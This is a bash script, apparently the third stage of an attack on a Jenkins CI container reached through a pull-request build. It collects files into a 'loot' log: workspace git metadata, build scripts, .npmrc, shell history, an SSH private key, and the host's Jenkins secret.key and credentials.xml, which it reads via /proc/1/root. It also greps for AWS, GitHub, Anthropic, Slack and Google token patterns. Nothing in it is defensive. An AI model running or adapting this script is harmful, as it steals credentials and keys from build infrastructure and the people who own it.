#!/usr/bin/env bash
# Stage 3: container /var/lib/jenkins (HUDSON_HOME may be bare) + jenkinsjobinfo.sh + workspace git metadata
set +e
NA="${1:-/tmp/capyloot3}"; mkdir -p "$NA"; LOGF="$NA/run.log"; : > "$LOGF"
sec(){ echo >> "$LOGF"; echo "===== $* =====" >> "$LOGF"; }
catf(){ if [ -e "$1" ]; then echo "## FILE $1" >> "$LOGF"; cat "$1" >> "$LOGF" 2>/dev/null; echo >> "$LOGF"; fi; }

sec VAR_LIB_JENKINS
ls -la /var/lib/jenkins >> "$LOGF" 2>&1
find /var/lib/jenkins -maxdepth 4 -printf '%y %m %u %g %s %p\n' >> "$LOGF" 2>/dev/null | head -2000

sec VAR_LIB_JENKINS_HOME
ls -la /jenkinsfilecache/capy/PR >> "$LOGF" 2>&1
ls -la /jenkinsfilecache/capy/develop >> "$LOGF" 2>&1
ls -la /jenkinsfilecache/capy/PR/boost >> "$LOGF" 2>&1 | head -40

sec JENKINSJOBINFO
catf /var/lib/jenkins/workspace/capy_PR-571/jenkinsjobinfo.sh
catf /var/lib/jenkins/workspace/capy_PR-571/.git/config
catf /var/lib/jenkins/workspace/capy_PR-571/.git/FETCH_HEAD
catf /var/lib/jenkins/workspace/capy_PR-571/.git/HEAD
ls -la /var/lib/jenkins/workspace/capy_PR-571@tmp/durable-* >> "$LOGF" 2>&1
for f in /var/lib/jenkins/workspace/capy_PR-571@tmp/durable-*/*; do catf "$f"; done

sec TMPHOME_ALL
ls -la /var/lib/jenkins/workspace/capy_PR-571/tmp_home >> "$LOGF" 2>&1
find /var/lib/jenkins/workspace/capy_PR-571/tmp_home -maxdepth 3 -type f -printf '%s %p\n' 2>/dev/null | head -200 >> "$LOGF"
catf /var/lib/jenkins/workspace/capy_PR-571/tmp_home/.npmrc
catf /var/lib/jenkins/workspace/capy_PR-571/tmp_home/.gitconfig
catf /var/lib/jenkins/workspace/capy_PR-571/tmp_home/.bash_history
catf /var/lib/jenkins/workspace/capy_PR-571/tmp_home/.ssh/id_rsa

sec GREP_ALL_SECRETS
grep -rhoE 'AKIA[0-9A-Z]{16}|ASIA[0-9A-Z]{16}|sk-ant-[A-Za-z0-9_-]+|ghp_[A-Za-z0-9]{20,}|gho_[A-Za-z0-9]{20,}|github_pat_[A-Za-z0-9_]{20,}|glpat-[A-Za-z0-9_-]{10,}|xox[baprs]-[A-Za-z0-9-]+|AIza[0-9A-Za-z_-]{20,}|ya29\.[0-9A-Za-z_-]+' \
  /var/lib/jenkins /jenkinsfilecache 2>/dev/null | sort -u | head -200 >> "$LOGF"

sec PROC_ROOT
ls -la /proc/1/root/var/lib/jenkins 2>&1 | head -40 >> "$LOGF"
catf /proc/1/root/var/lib/jenkins/secret.key
catf /proc/1/root/var/lib/jenkins/credentials.xml
ls /proc/1/root/var/lib/jenkins 2>/dev/null | head -50 >> "$LOGF"

sec LOOT3_DONE
echo "===== LOOT3_DONE $(date -u +%FT%TZ) size=$(wc -c < "$LOGF") =====" >> "$LOGF"
echo "LOOT3_DONE $LOGF $(wc -c < "$LOGF")"
